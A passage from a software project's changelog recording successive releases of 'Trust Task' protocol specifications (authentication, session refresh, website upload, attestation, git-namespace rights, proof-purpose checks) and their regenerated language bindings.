  webvh#238 kept three REST auth routes because no Trust Task covered them: the VTA-proxied SIOPv2 login (`POST /api/auth/challenge` + `POST /api/auth/`) and the session-key-bound refresh (`POST /api/auth/refresh`). This PR closes both gaps so webvh can delete its last REST auth routes.

  - **`auth/authenticate/0.3`** — adds an optional proxied form. `payload.principal` names the VID being authenticated as when it differs from the document's `issuer`; `payload.delegationEvidence` carries whatever the auth service's own policy requires as evidence that `issuer` (the delegate, e.g. a holder's VTA) may act for `principal`. The resulting `Session.subject` is `principal`; the new `Session.actor` (shared `_shared/0.3` Session schema) records the delegate, so audit and revocation never conflate the two. The ordinary (self-authenticating) form from 0.2 is unchanged, including the `sessionKey` binding.
  - **`auth/refresh/0.2`** — accepts a `proof` made by the session key bound at login (`auth/authenticate/0.2`/`0.3`), required in addition to the refresh token whenever the located session carries one (`sessionKeyProofRequired` otherwise). Adds an absolute session lifetime rule: refresh MUST NOT advance `Session.expiresAt` past `Session.absoluteExpiresAt`, refusing with `sessionLifetimeExceeded` once reached — the session key is never accepted as approval/step-up authority, only as a binding check layered on the bearer token.

  Both specs add an `## Authorization` section (framework 0.6.0, required for consequential tasks), the four Security & Privacy sub-headings covering delegation abuse, stolen session keys and refresh-token theft with valid/invalid examples, and `## Changes from` sections.

  All four bindings (Rust, TypeScript, Go, Dart) regenerated and cross-checked.

  ## Test plan

  - [x] `npm run validate`
  - [x] `npm run check-bindings`
  - [x] `cargo test -p trust-tasks-rs -- specs::auth` (81 passed)
  - [x] `cargo test -p trust-tasks-rs --features validate -- specs::auth::authenticate::v0_3 specs::auth::refresh::v0_2` (8 passed, including `rejects_invalid_examples`)

## 0.21.13 — 2026-09-28


### Added

- **vta/contexts/update-did**: 1.1 — clear a context's DID with did: null (#684)

* feat(vta/contexts/update-did): 1.1 — clear a context's DID with did: null

  1.0 required a non-empty `did`, and `vta/contexts/update` only ever sets
  one, so once a context had a DID it could be replaced but never removed.
  The VTA refuses to delete a DID a context acts as and tells the operator
  to reassign it — which left no way to retire a context's last DID short
  of assigning one they did not want.

  1.1 makes `did` nullable: `null` leaves the context with no DID, the
  same state as one created without, and the record comes back with `did`
  absent. A string `did` must now match the DID Core §3.1 grammar; 1.0's
  `minLength: 1` accepted "did:" and "hello" as identities. Both are
  permitted as a MINOR bump on a draft spec (SPEC §5.2), and a 1.1
  consumer must still accept 1.0.

## 0.21.12 — 2026-09-28


### Added

- **vtc/website**: Website content moves as a chunked Trust Task transfer (#682)

Replaces the raw-byte REST routes (GET/PUT /website/files/{path}, POST /website/deploy) with Trust Tasks, modelled on backup/* and reusing vta/_shared/0.1/backup-transfer's chunk vocabulary:

  - vtc/website/upload/begin — commits the target (a file at a path, with optional ifMatch, or a whole-site bundle), total size, whole-content SHA-256 and every chunk digest before any byte moves.
  - vtc/website/upload/chunk — one chunk of up to 256 KiB, checked against the manifest on arrival; idempotent.
  - vtc/website/upload/commit — reassembles and verifies the SHA-256; writes a file target atomically, or stages a bundle.
  - vtc/website/upload/abort — discards an open or staged upload.
  - vtc/website/deploy — publishes a staged bundle (live replace, or a new managed generation with pruning).
  - vtc/website/files/show — ranged reads of up to 256 KiB with the whole-file etag.

  begin, chunk and files/show declare maxDocumentBytes (256 KiB, 352 KiB, 352 KiB response), so the community's 64 KiB default is not raised for every other task. Shared component vtc/_shared/0.1/website-transfer. Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vtc**: Trust Tasks for the community's REST-only admin surfaces (#680)

* feat(vtc): Trust Tasks for the community's REST-only admin surfaces

  Specifies, at 0.1, the VTC operations that existed only as REST routes, so each can be served as a sender-bound signed Trust Task over TSP, DIDComm or HTTPS:

  - auth/signing-key/{enroll,list,revoke} — delegated signing keys (the admin console's non-extractable browser key). Enrolment is signed by the key being enrolled (proof of possession) and names the identity it acts for; control of that identity is established by separate authority evidence, which the reference implementation takes as an operation-bound passkey step-up.
  - vtc/community/{branding,requested-attributes,join-discovery}/{show,update}
  - vtc/schemas/{register,list,show,delete} and vtc/schemas/accepts/{register,list,show,delete} — register and show declare maxDocumentBytes, since a credential schema exceeds the 64 KiB default.
  - vtc/vetting/vetters/grants/list, vtc/vetting/auto-grant/{show,update}, vtc/vetting/revocations/list
  - vtc/relationships/{suspend,restore} — the edge issuer's own proof replaces the REST pop authorization.
  - vtc/join-requests/vetting/show, and vtc/join-requests/query — its own task rather than credential-exchange/*, because an administrator instructs the verifier, which alone can author the query's challenge.
  - vtc/rooms/list — under vtc/, not rooms/, because it is authorized by host ACL and rooms invariant I5 forbids that for any rooms/* task.

  Shared components: auth/_shared/0.1/signing-key and vtc/_shared/0.1/{community-presentation,schema-registry,vetting-auto-grant,relationship-lifecycle}. Relationship persona attach/detach stays out, blocked on dtgwg-cred-spec#9. Bindings regenerated for Rust, TypeScript, Go and Dart.

- **spec-meta**: A specification declares its own maximum document size (#679)

Adds an optional front-matter member, maxDocumentBytes { request?, response?, rationale }, stating the largest serialized Trust Task document (proof included, transport envelope excluded) of each variant that a consumer serving the task must not refuse on grounds of size alone, and should refuse beyond with malformedRequest.

  SPEC §12.4 already tells a consumer to bound what it parses at "a body-size limit appropriate to the Trust Task specification's payload", and §7.3 item 19 notes that a transport-layer limit is the wrong place to pick the number; until now no specification could say what it was. A consumer serving many tasks therefore applied one blanket cap sized for the small ones, and a task that legitimately carries a JSON Schema or a chunk of a file was refused. This lets the bound be stated, and enforced, per type.

  - specs/spec.meta.schema.json: the member (at least one variant, 1 KiB to 16 MiB; larger content belongs in a chunked transfer).
  - trust-tasks-codegen: reads it and emits Payload::MAX_DOCUMENT_BYTES on the request and response impls, plus schema_index::max_document_bytes_for(type_uri) for a dispatcher that learns the type before parsing. An absent variant never inherits the other's bound.
  - trust-tasks-rs: the trait constant, defaulting to None.
  - check-bindings: holds Rust's constants to the front matter, re-derived independently.
  - CONTRIBUTING-SPECS: when and how to declare it.

  Rust only for now, like ERROR_CODES; the TypeScript, Go and Dart generators do not emit it yet. The framework text (a §7.3 item) is proposed in the canonical specification repository; this is the registry's half.



### Specifications

- **webvh/witness/sign**: Let a witness sign the entry that deactivates a DID (#681)

## 0.21.11 — 2026-09-28


### Added

- **trust-task-discovery**: Publish 0.3, a responder advertises its acceptance window (#677)

A consumer refuses a document whose issuedAt lies outside its acceptance
  window (SPEC §7.2 item 13), and the framework leaves that window to the
  consumer's policy. A producer that holds a document before delivering it
  (store-and-forward, retry, escalation, a queue replayed after a restart)
  cannot tell a document the consumer will still accept from one it will
  refuse as expired. So it cannot tell when to issue a new attempt (SPEC
  §8.4) instead. The only alternative is a constant both ends share.

  - specs/trust-task-discovery/0.3: the response gains an optional
    acceptanceWindow { maxAgeSeconds, clockSkewSeconds }, in whole seconds.
    It appears at the response level, and on an expanded supportedTypes
    entry, where the entry's value takes precedence.
    - Responder: MUST NOT state a window wider than it applies, and is not
      bound by what it advertised.
    - Discoverer: authenticated responses only. SHOULD NOT send after
      issuedAt + maxAge, and MUST NOT after issuedAt + maxAge + skew. It
      issues a new attempt instead (fresh id and issuedAt, same thread,
      new proof), and never re-stamps under the original id (idConflict).
      It does not issue a new attempt of a consequential task unless a
      repeat is harmless or recognizable. It never backdates to fit a
      window, bounds its new attempts, and treats a refusal as the answer.
    - Absent: the discoverer has learnt nothing. It falls back to the
      window the task's specification states (item 17) or its own, with
      the typical skew tolerance of at most 60 s. Absence is never read as
      "no window".
    - The response is closed, so a 0.2 discoverer that validates would
      reject the member. §5.2 makes an added optional member a MINOR
      increment, hence 0.3 rather than an edit to 0.2.
    - Response-side invalid examples: a missing member, a zero max age,
      negative skew, fractional or string values, an unknown member, and
      a malformed entry-level window.
  - trust-tasks-codegen: a payload.invalid-examples.json fixture may carry
    "variant": "response". It is checked against Response and its
    sub-schema by a separate rejects_invalid_response_examples test. It is
    refused in a spec with no response. Existing fixtures, and every other
    generated module, are unchanged.
  - CONTRIBUTING-SPECS.md documents the variant.
  - Bindings regenerated (Rust, TS, Go, Dart).

  The framework text (SPEC §10) still names 0.2 as the current version.
  That is a change to the canonical repository and follows separately.

  Proposed from OpenVTC/verifiable-trust-infrastructure#1799, where both
  ends currently share a constant window.

## 0.21.10 — 2026-09-28


### Added

- **auth**: Authenticate 0.2 binds a session key to the session (#675)

A wallet login signs the auth/challenge/auth/authenticate exchange with the
  subject's own key, which today means one wallet prompt per console call for
  the lifetime of the session -- there is no equivalent of the passkey login
  path's browser-bound key. This adds an optional payload.sessionKey (a
  did:key VID) to auth/authenticate: the producer generates it fresh per
  login, ideally as a non-extractable key, and the consumer binds it to the
  session it creates. Once bound, a proof by that key stands in for the
  subject for that session only -- bounded by the session's expiry and acr,
  and never accepted where a spec requires an assertionMethod attestation
  (auth/step-up/approve-response, task-consent/decision, confirm/response).
  Consumers that don't support the requested key type MAY refuse with the new
  auth/authenticate:sessionKeyUnsupported code.

  The shared Session shape gains the same optional sessionKey member, as a new
  _shared/0.2 component version (auth/whoami and auth/sessions/list still pin
  0.1 and would need their own version bump to surface it -- out of scope
  here). wireCompatibleWith was considered and not declared: 0.2 is a strict,
  non-identical superset of 0.1's wire shape, not the wire-identical case that
  field is for.

  Regenerated all four bindings (Rust, TS, Go, Dart) and confirmed
  check-bindings agrees across all of them.

## 0.21.9 — 2026-09-27


### Added

- **vta/services**: Rollback 1.1 with a mediator drain window (#670)

`vta/services/rollback/1.1` adds an optional `drainTtlSecs`, the member
  update 1.1 added in #656, with the same rules. A rollback of a mediated
  transport (`didcomm`, `tsp`) can move it off its current mediator, which then
  drains; 1.0 gave the operator no say in how long, so the agent could only apply
  its default. The VTA's CLI (`services didcomm rollback --drain-ttl`) and SDK
  carry an operator-chosen window that rollback 1.0 cannot express, so a rollback
  landing on a drain transition silently took the default.

  - Refused (`malformedRequest`) for `rest` and `webauthn`.
  - Absent takes the agent's default; a value below the floor may be raised to
    it, and must be over a request carried by the mediator being replaced.
  - One mediator carrying both mediated transports drains once, reported by a
    single `drainUntil`.
  - Accepted with no effect when the rollback leaves no mediator draining, since
    whether it drains depends on stored state the operator may not have in view.

  A 1.0 request is a valid 1.1 request; the response is unchanged (the shared
  `RollbackResult` already carries `drainingMediator` and `drainUntil`).

  Rust, TypeScript, Go and Dart bindings regenerated.



### Documentation

- **specs**: Operational examples sign for authentication (#669)

VTI-KEY-022 (#637) moved a Trust Task document's proof default to
  proofPurpose: authentication, reserving assertionMethod for the closed
  list of attestations and approver decisions (auth/step-up/approve-response,
  task-consent/decision, confirm/response). #637's own sweep updated the
  top-level examples that existed at the time; this catches the git-ns
  minor versions published after that sweep, plus acl/swap-key,
  did-management/did/publish and SPEC.md's own examples, which still
  showed assertionMethod on an operational document's proof.

  Left unchanged: real attestations (task-consent/decision,
  auth/step-up/approve-response, confirm/response), embedded
  credentials and signed artefacts (vetting cards, witness proofs, the
  vault/credentials responses, the role credential in
  vtc/vetting/vetters/grant), DID-document verification-relationship
  references, the generic keys/derive-and-sign-document signing service,
  vault/sign-trust-task (PR #667 is open against it), and the
  provision/integration invalid-examples fixtures that already
  demonstrate this rule.

  Regenerated all four bindings; only Rust had a diff, since its codegen
  embeds each spec's fenced examples as conformance tests.

## 0.21.8 — 2026-09-27


### Specifications

- **vault/sign-trust-task**: The proof purpose follows the document type (#667)

* spec(vault/sign-trust-task): the proof purpose follows the document type

  An operational document is signed for authentication; assertionMethod only
  for types whose specification defines them as the issuer's attestation
  (approve-response, task-consent/decision, confirm/response). The maintainer
  decides it from type, never the consumer. Aligns 0.1 and 0.2 with the
  framework's proof-purpose rule.

## 0.21.7 — 2026-09-27


### Fixed

- **codegen**: Generate usable types for oneOf branches that use not (#665)

typify (0.6) merges a `oneOf` branch's own keywords into the untagged
  enum variant it synthesizes for that branch. A bare `not: {"required":
  ["x"]}` is a shape it handles directly — property `x` is simply absent
  from that variant. Wrap the same exclusion in `anyOf` (the shape a
  3-way mutual-exclusion group needs, e.g.
  auth/passkey/enroll/invite/update/0.1's role/expiresAt/extendBy) and
  typify's merge instead produces an uninhabited `pub enum
  PayloadVariant0 {}` for that branch, so a payload carrying only `role`
  (plus `inviteId`) could never deserialize — and silently drops a
  property required only by that branch from every *other* branch's
  variant too, so `role` + `expiresAt` together also failed to
  round-trip. auth/revoke-session/0.2 has the same three-way `not:
  {anyOf: [...]}` shape and produced the same uninhabited nested type,
  though there it never broke a valid document (no shared field to
  drop).

  Only conformance example exercised extendBy alone, which is why this
  was never caught. Added role-only, expiresAt-only and role+expiresAt
  examples to auth/passkey/enroll/invite/update/0.1's spec.md, one per
  oneOf branch plus their combination.

  Fixed with a new preprocessing pass in trust-tasks-codegen,
  desugar_oneof_with_compound_not, which drops a oneOf combinator from
  the copy of the schema handed to typify whenever any branch's not is
  more than a single {"required": ["x"]} guard. Re-expressing the oneOf
  as anyOf (at least one) plus a pairwise not (no two at once) -
  oneOf's own JSON Schema definition - was tried first and does not
  help: typify applies the identical broken merge to a not wrapping
  anyOf/allOf regardless of which combinator carries it. The wire
  schema (SCHEMA_JSON / ValidatedPayload::validate_value, and the
  TypeScript/Go/Dart bindings, generated independently of typify) is
  captured before this pass runs and is unaffected, so the actual
  mutual-exclusion constraint is still enforced at runtime; only the
  Rust type for the two affected specs becomes fully permissive, matching
  what the other three languages already generate for this schema. A
  plain discriminated oneOf (every branch's not, if any, a single
  {"required": ["x"]}) is untouched and still renders as a clean Rust
  enum.

  Scanned every schema under specs/ for a oneOf/anyOf branch using not.
  Only these two combine it with oneOf; the rest (auth/revoke-session/0.1,
  vta/app-state/put/1.0, vta/app-state/put-many/1.0,
  vtc/registry/sync-jobs/retry/0.1, credential-exchange/issue/0.1, and a
  few uses of not outside any oneOf) were unaffected and are unchanged
  after regenerating.

  Regenerated all four bindings; only the two affected Rust modules
  changed.

## 0.21.6 — 2026-09-27


### Added

- **vta**: Trust Tasks for the VTA's REST-only health, restore-status, session-revocation and wrapping-key routes (#663)

* feat(vta): Trust Tasks for the VTA's REST-only health, session-revocation and wrapping-key routes

  Three Verifiable Trust Agent routes were reachable only over REST. Each
  gets a Trust Task, so an agent serves it identically over TSP, DIDComm
  and HTTPS.

  - vta/health/details/0.1 replaces GET /health/details: version,
    mediator, seal and at-rest encryption state, TEE status, TSP
    advertisement, and the restore the agent's state derives from.
    Public, anonymous, request proof OPTIONAL and response proof
    REQUIRED, like vta/attestation/status/0.1.
  - auth/revoke-session/0.2 replaces DELETE /auth/sessions?did=: adds a
    `subject` form ending every session of a subject the producer could
    withdraw the access of (a scoped administrator cannot reach an
    unrestricted one), answers a refusal with permissionDenied, and drops
    0.1's `notOwner`, which contradicted 0.1's own non-disclosure rule.
    Backwards-compatible: every 0.1 payload is a valid 0.2 payload.
  - keys/import-wrapping-key/0.1 replaces GET /keys/import/wrapping-key:
    a fresh, single-use, minutes-long key a producer seals a private key
    to for keys/import's privateKeySealed carrier over a transport that
    is not end to end. Returned as an Ed25519 did:key; the response proof
    is REQUIRED because the TLS terminator the task routes around could
    otherwise substitute its own key.

  Rust, TypeScript, Go and Dart bindings regenerated.

## 0.21.5 — 2026-09-27


### Added

- **did-management**: Trust Tasks for the DID hosting service's REST-only surface (#661)

* feat(did-management): Trust Tasks for the DID hosting service's REST-only surface

  Specs for every remote surface of affinidi-webvh-service that had none, so each can move onto the service's central Trust Task dispatch over TSP, DIDComm and HTTPS:

  - did-management: did/log, agent-name/resolve, domain/list, registry/list|get|check|purge-domain, stats/get|timeseries, server/config|info, identity/list|retire, and _shared/0.2 service-instance.
  - did-management/replica/domain: upsert, assign, unassign, purge (the control plane to edge hop, today sent on the admin URIs or unspecified).
  - webvh: sync/update 0.2 and sync/delete 0.2 (proof required, a disabled member, watchers as replicas), sync/batch 0.1, witness/sign and witness/key/create|list|delete.
  - auth: step-up/start (replaces the bespoke REST start/finish paths), and passkey/enroll/invite/list|update|revoke addressed by inviteId, never by token.

  Every task requires a proof except the public did-management/server/info read. Bindings regenerated for Rust, TypeScript, Go and Dart.

## 0.21.4 — 2026-09-27


### Added

- **git-ns**: Administrator reads — view 0.5, namespace/list and repo/list (#659)

* feat(git-ns): administrator reads — view 0.5, namespace/list and repo/list

  Three signed read tasks replace the bearer-authenticated administrator
  views VTCs served beside git-ns/view:

  - git-ns/view/0.5 adds scope: administrator (everything in the
    namespaces the caller administers, reasons included) and
    breakGlass: true (narrow to break-glass records). The response is
    0.4's.
  - git-ns/namespace/list/0.1 lists administered namespaces with admins,
    repository count, bridge, role map and forge status.
  - git-ns/repo/list/0.1 lists repositories in administered namespaces
    with owners, right counts, bootstrap, sync and the bridge's report.

  Proof REQUIRED on all three; no side effects. Authority is the
  community-administrator capability (every namespace) or a live explicit
  git.ns.admin (that namespace); each declares notAdministrator, answered
  alike for an unknown namespace and one the caller does not administer.

- **auth/passkey**: An administrator lists one member's passkeys (admin-list 0.1) (#658)

auth/passkey/list lists only the signer's own credentials and refuses a
  subject in the payload, so no task let an administrator see which step-up
  passkeys a member holds — and so which credentialId to hand to
  auth/passkey/revoke/start 0.2.

  auth/passkey/admin-list 0.1:

  - Proof REQUIRED: the administrator is the issuer. The subject and a purpose
    (session | stepUp, no default) are named in the payload, and are a request,
    never a grant: the consumer authorises the administrator over that subject
    from its own state.
  - Refusals, in order: notAdministrator (before the subject is looked at);
    subjectUnknown, also for a subject outside the administrator's authority,
    so the code is no oracle; purposeNotSupported; subjectNotMember.
  - The response is { subject, purpose, credentials }, each a ListedCredential
    of credentialId, deviceLabel, registeredAt, lastUsedAt and signCount — no
    key material, no public key, no attestation, additionalProperties false.
    The counter is disclosed to the administrator, as the operator who acts on
    a cloning signal.
  - sideEffects none: listing touches no counter and no last-used time.
  - Privacy: only administrators with authority over the subject; the family
    audits writes, not reads, and a consumer that audits administrative reads
    SHOULD include this one.

  Rust, TypeScript, Go and Dart bindings regenerated.

## 0.21.3 — 2026-09-26


### Added

- **vta/services**: Report, and update 1.1 with a mediator drain window (#656)

* feat(vta/services): report, and update 1.1 with a DIDComm drain window

  Two gaps that keep the VTA's service management on bespoke REST routes, found
  moving the SDK onto the Trust Task spine.

  - `vta/services/report/0.1` — per-mediator inbound counts and each sender's
    last-seen mediator over a window, so an operator can tell who is still on the
    old route before ending a drain. Today it exists only as a bearer-token REST
    route (`GET /mediators/report`). Operator-only, with a REQUIRED request proof:
    the response is a contact log of other parties' DIDs, which the recipient may
    release only to a signer it has decided is the agent's operator.
  - `vta/services/update/1.1` — adds an optional `drainTtlSecs` for `didcomm`.
    Replacing the mediator drains the old one, and 1.0 gave the operator no say in
    how long, so the agent could only apply its default. The REST route and the
    CLI (`services didcomm update --drain-ttl`) carry an operator-chosen window;
    without it here, moving the CLI to the Trust Task would silently drop the
    option. A 1.0 request is a valid 1.1 request; a value below the recipient's
    floor may be raised to it, and must be over a DIDComm-carried request.

  (`services/report` was pushed to #654 after it merged, so it did not ship there.)

  Rust, TypeScript, Go and Dart bindings regenerated; `npm run build` (strict
  Security & Privacy), `check-bindings` and the Rust tests (903) pass.

## 0.21.2 — 2026-09-26


### Added

- **vta/attestation**: Status, report and config-report as Trust Tasks (#654)

A VTA running in a TEE answers three attestation reads today only as
  unauthenticated REST routes (`GET /attestation/status`, `POST`/`GET
  /attestation/report`, `POST /attestation/config-report`), and a DIDComm
  protocol arm nothing sends to. Specifying them lets the agent serve them on its
  Trust Task spine over TSP, DIDComm and HTTPS alike, and retire both.

  - `vta/attestation/status/0.1` — which TEE the agent detected at boot. A claim,
    not evidence; it tells the verifier what to ask for.
  - `vta/attestation/report/0.1` — fresh evidence binding a verifier-chosen
    32-byte nonce and the agent's DID. The nonce is REQUIRED: there is no
    nonce-less (cached) form, because a report nobody asked for is one anybody can
    replay.
  - `vta/attestation/config-report/0.1` — fresh evidence binding the nonce and
    the SHA-384 of the canonical, secret-free view of the configuration the
    enclave booted, so a tenant can check operator-supplied settings (its KMS key)
    before onboarding.

  All three: request proof OPTIONAL (a verifier asks before it trusts the agent,
  often with no key the agent knows, and the nonce is what makes an answer its
  own), response proof REQUIRED (the agent's `authentication` signature ties its
  DID to the evidence it returns), no side effects, transient retention. Each
  spec states the verifier's checks — vendor root, measured image, the nonce
  inside the evidence, and the DID the evidence binds against the document's
  issuer.

  Rust, TypeScript, Go and Dart bindings regenerated; `npm run build`,
  `check-bindings` and the Rust tests pass.

## 0.21.1 — 2026-09-26


### Fixed

- **git-ns/view**: 0.4 requires a proof, as 0.1–0.3 do (#652)

#642 made `proof` REQUIRED on git-ns/view 0.1, 0.2 and 0.3, because the
  VTC answers the caller about their own namespaces, rights and linked
  accounts and must know from the document itself who the caller is.
  View 0.4 (#641) was written against the earlier text and landed after,
  still declaring `proof` RECOMMENDED with the old transport-integrity
  rationale.

  View 0.4 now declares `proof` REQUIRED with 0.3's rationale. Nothing
  else in the specification discussed the proof. Bindings regenerated for
  Rust, TypeScript, Go and Dart: `IS_PROOF_REQUIRED` is true for v0_4.

  No other version added by #635–#651 declares a weaker proof
  requirement than its predecessor.

## 0.21.0 — 2026-09-26


### Added

- **git-ns**: Separation of duties for elevated rights, with an audited break-glass (#641)

* feat(git-ns): separation of duties for elevated rights, with an audited break-glass

  An elevated git right (git.ns.admin, git.repo.create, git.repo.own) is now
  always granted by someone other than its recipient, and the one way to give
  oneself one is an explicit, justified, highly visible break-glass that another
  administrator ratifies or revokes.

  - git-ns/right/grant 0.3: fixed rule 7, separation of duties, refused with
    git-ns:selfGrantNotAllowed. It binds every task that records a right on the
    actor's own authority (drift/resolve adopt, repo/adopt, namespace/reseat);
    bind and repo/create are not self-grants. Rules 3 and 4 count only records
    with no expiry that are not unratified break-glass.
  - git-ns/right/break-glass 0.1 (new): self-grant of an elevated right the
    actor may already grant, or git.ns.admin on a headless namespace for a
    community administrator. Mandatory justification, destructive, immediate,
    no expiry, highest-severity audit, notice to every administrator, visible
    until ratified or revoked. Policy may disable, delay or tighten it, never
    quieten it.
  - git-ns/right/ratify 0.1 (new): another administrator clears the flag,
    bound to the breakGlass.at they read.
  - git-ns/right/break-glass-notice 0.1 (new): the VTC's signed push to every
    community administrator and namespace admin, for break-glass, ratified and
    revoked.
  - git-ns/right/revoke 0.3: any community administrator may revoke an
    unratified break-glass record; policy cannot refuse that.
  - git-ns/view 0.4: unratified break-glass records go to every administrator
    they concern, whatever else the caller may see.
  - git-ns/_shared 0.4: BreakGlass, RightRecord.breakGlass, ElevatedRight.

  Rust, TypeScript, Go and Dart bindings regenerated.

- **git-ns**: Drift/resolve 0.3 binds an adoption to the member it names (#640)

* feat(git-ns): drift/resolve 0.3 binds an adoption to the member it names

  A drift/resolve 0.2 adoption did not name who receives the right. The VTC
  resolved the item's forge account to whoever had linked it when the task
  ran, so an account unlinked and linked again, to someone else, between the
  resolver reading the item and signing granted a right, published to the
  Trust Registry, to a member the resolver never saw. The signed document
  said nothing otherwise: observed bounded which role an adoption records,
  nothing bounded to whom.

  drift/resolve 0.3 adds `subject`, the DID of the member the resolver read
  as linked to the account. It is required for adopt and absent for revert,
  refused as malformedRequest otherwise (as a missing `observed` is, and
  likewise stated in prose rather than a schema conditional). The VTC adopts
  only while the account is still linked to exactly that member, re-checked
  under the same exclusion as the write that records the right, and refuses
  otherwise with the new git-ns/drift/resolve:subjectChanged.

  Versioning. A 0.2 document is a 0.3 document with no `subject`: still a
  valid revert, now a malformed adopt. Required-for-one-action is not
  backwards-compatible, so this is a MINOR increment under the draft
  allowance of SPEC 5.2. A VTC serving older versions SHOULD NOT accept a
  0.1 or 0.2 adopt, since it cannot know whom that resolver meant, and SHOULD
  refuse one naming 0.3.

  git-ns/view still returns a member only their own account links, so a
  client that has only git-ns/view cannot adopt another member's role; the
  spec says so. Invalid examples cover a DID URL, shell metacharacters and a
  list as `subject`.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **git-ns**: Re-project roles on demand, and the bridge reports its role map (#639)

* feat(git-ns): re-project roles on demand, and the bridge reports its role map

  A bridge's role map (which forge role own, maintain and commit.sign get)
  is the community's to configure per bridge, forge, namespace and
  repository, but nothing told the VTC what map was in force, and a
  change reached a repository only at its next unrelated projection.

  - git-ns/bridge/event 0.3: a new event type, roleMapReported. The bridge
    reports, per namespace, its role map as the forge applies it (rounded
    onto the forge's ladder: `none` < `read` < `triage` < `write` <
    `maintain` < `admin`), each repository whose map differs (`repos`), and
    each repository whose roles it last projected under a different map
    (`stale`). Sent at start-up, on a map change and after bindCompleted.
    The map has no member for git.ns.admin: a namespace admin projects to
    no forge role whatever the configuration. The VTC refuses an unordered
    map, confines `repos` and `stale` to the namespace, uses the map
    wherever it shows or derives a forge role, and SHOULD re-project each
    stale repository. Everything else is restated unchanged from 0.2; the
    schema pins _shared/0.3, wire-identical for every event shape.

  - git-ns/roles/reproject 0.1 (new): a community administrator, or a
    namespace admin by explicit record, has the VTC send the complete
    desiredRoles of one repository, or of every active or orphaned
    repository in a namespace, again. No right changes and nothing is
    published; the audit record says who asked and why. Refused in manual
    mode (manualMode) and while the bridge has no access (noForgeAccess).

  - git-ns/drift/resolve 0.2 (draft, in place): the projected right of a
    role is the lowest right whose role in the bridge's reported map is
    that role; the default map without a report.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vta/webvh/dids/keys**: Named key roles and per-role rotation for a VTA's DIDs (#638)

* feat(vta/webvh/dids/keys): named key roles and per-role rotation for a VTA's DIDs

  Adds the Trust Tasks every client uses to manage the key roles of the
  did:webvh identities a VTA holds keys for (its own, and those of the
  VTCs and VTNs provisioned on it), aligned with the VTI key-roles draft
  (dtgwg-vti-spec#42): attestation, operational, messaging and update.

- **git-ns/account/unlink**: A member unlinks their own forge account (#636)

* feat(git-ns/account/unlink): a member unlinks their own forge account

  git-ns/account/link said a binding lasts "until the member unlinks or
  leaves", but no task unlinked: the only way to drop an account was to
  link another on the same forge, or to leave the community.

- **git-ns**: Bridge/job 0.4 and namespace/reseat 0.3, a namespace admin gets no forge role (#635)

* feat(git-ns): bridge/job 0.4 and namespace/reseat 0.3 — a namespace admin gets no forge role

  A namespace admin exercises git.ns.admin through the VTC and its bridge,
  never through a forge role: the bridge does not make them an owner of the
  organisation and gives them no role on any repository for it.

  git-ns/bridge/job 0.4:
  - desiredRoles carries, per person, the highest right recorded in their
    own name on the repository (own, maintain or commit.sign there, or
    commit.sign on the namespace), never one held only because git.ns.admin
    implies it. A namespace admin with none is listed at git.ns.admin, which
    every adapter maps to no role, so the bridge takes off a role it manages
    that they still hold. An admin who is also a recorded owner is listed as
    the owner.
  - Each forge account appears in desiredRoles at most once.
  - repo is required for projectRoles: the namespace-level job, which only
    ever projected git.ns.admin as organisation owners, no longer exists.
  - removeAccounts may name an account listed at git.ns.admin.
  - A VTC must not send 0.4 to a bridge that has not shown it takes 0.4, and
    should read an unsupportedType or unsupportedVersion refusal as the
    bridge taking only earlier versions.

  git-ns/namespace/reseat 0.3: step 8 no longer queues a namespace-level
  forge projection. Wire-identical to 0.2.

  Earlier versions are unchanged. Both are draft, so the breaking changes
  ship as MINOR increments under the draft allowance of SPEC 5.2.



### Security

- **didcomm**: A consumer may require a proof over DIDComm (#642)

The DIDComm binding lets a producer omit `proof` because the envelope
  authenticates the sender. A consumer that authorizes on the sender's identity
  now MAY decline that allowance and require an in-band proof on every document
  it accepts over the binding, rejecting a document without one as
  `proofRequired` and one whose proof does not identify the transport sender as
  `identityMismatch`. A producer SHOULD include a proof on every document it
  sends over DIDComm so it is accepted either way.

  The tasks whose consumer authorizes or answers on the caller's identity alone
  now declare `proof` REQUIRED, so the identity rests on the document on every
  transport:

  - vtc/vetting/vetters/profile/0.1
  - vtc/vetting/vetters/resend/0.1
  - vtc/members/personhood/challenge/0.1
  - git-ns/view/0.1, 0.2 and 0.3
  - git-ns/account/link-status/0.1

  All are drafts, edited in place. Bindings regenerated for Rust, TS, Go and
  Dart.

- **proof**: Check a proof's verificationMethod against its proofPurpose (#637)

* security(proof)!: check a proof's verificationMethod against its proofPurpose

  The stock Verifier accepted a proof signed by any key listed under the
  issuer's authentication or assertionMethod, whatever proofPurpose the proof
  declared. It did not check that the verification method's controller was the
  issuer. W3C Data Integrity requires both, through Controlled Identifiers
  v1.0 §3.3.

  - New ProofPurpose type (assertionMethod, authentication,
    capabilityInvocation, capabilityDelegation). Parsing refuses keyAgreement
    and unknown values.
  - New ProofPurposeResolver trait resolves a verificationMethod for one
    purpose. CachedDidResolver implements it. It requires the resolved
    document's id and the method's controller to be the DID that names the
    method. It requires the method to be listed under the relationship the
    purpose names, by absolute DID URL, by a fragment relative to the
    document id, or embedded. DidKeyResolver implements it with did:key's
    implicit relationships: the key named `did:key:<id>#<id>` signs for all
    four purposes, and an X25519 did:key signs for none.
  - Verifier resolves through a ProofPurposeResolver, so every proof is
    checked against its own purpose.
  - New PurposeBound wraps a ProofPurposeResolver as an upstream
    VerificationMethodResolver bound to one proof's purpose. It is for
    callers of DataIntegrityProof::verify.
  - sign_trust_task and ProofExt::sign default to proofPurpose authentication.
    They refuse a purpose that names no signing relationship.
  - Resolver errors name the rule that failed. They carry no DID, document or
    key material.



### Specifications

- **device**: Register the keyExport capability (#643)

keys/export-secret/0.1 authorizes against "standing over the key's
  scope" and leaves the grant's shape to the implementation. Where it is a
  device capability there should be a registered value, as there is for
  roomPresent and roomOpen, so implementations do not each carry a private
  one. The VTA already gates export on it.

  keyExport (key-export in the 0.1 casing) is deliberately separate from
  sign: a producer that may ask the custodian to use a key loses that the
  moment its entitlement changes, while a producer that took the key keeps
  it after its authority is withdrawn. export-secret now names the value
  and says a sign grant is not a keyExport grant. The value is additive,
  so a consumer that does not recognise it ignores it.

  Bindings regenerated (Rust, TS, Go, Dart); no version bumps.

## 0.20.8 — 2026-09-24


### Added

- **backup**: A node-neutral backup and restore family (#633)

`vta/backup/*` is the agent's descriptor-based backup and restore: a slot,
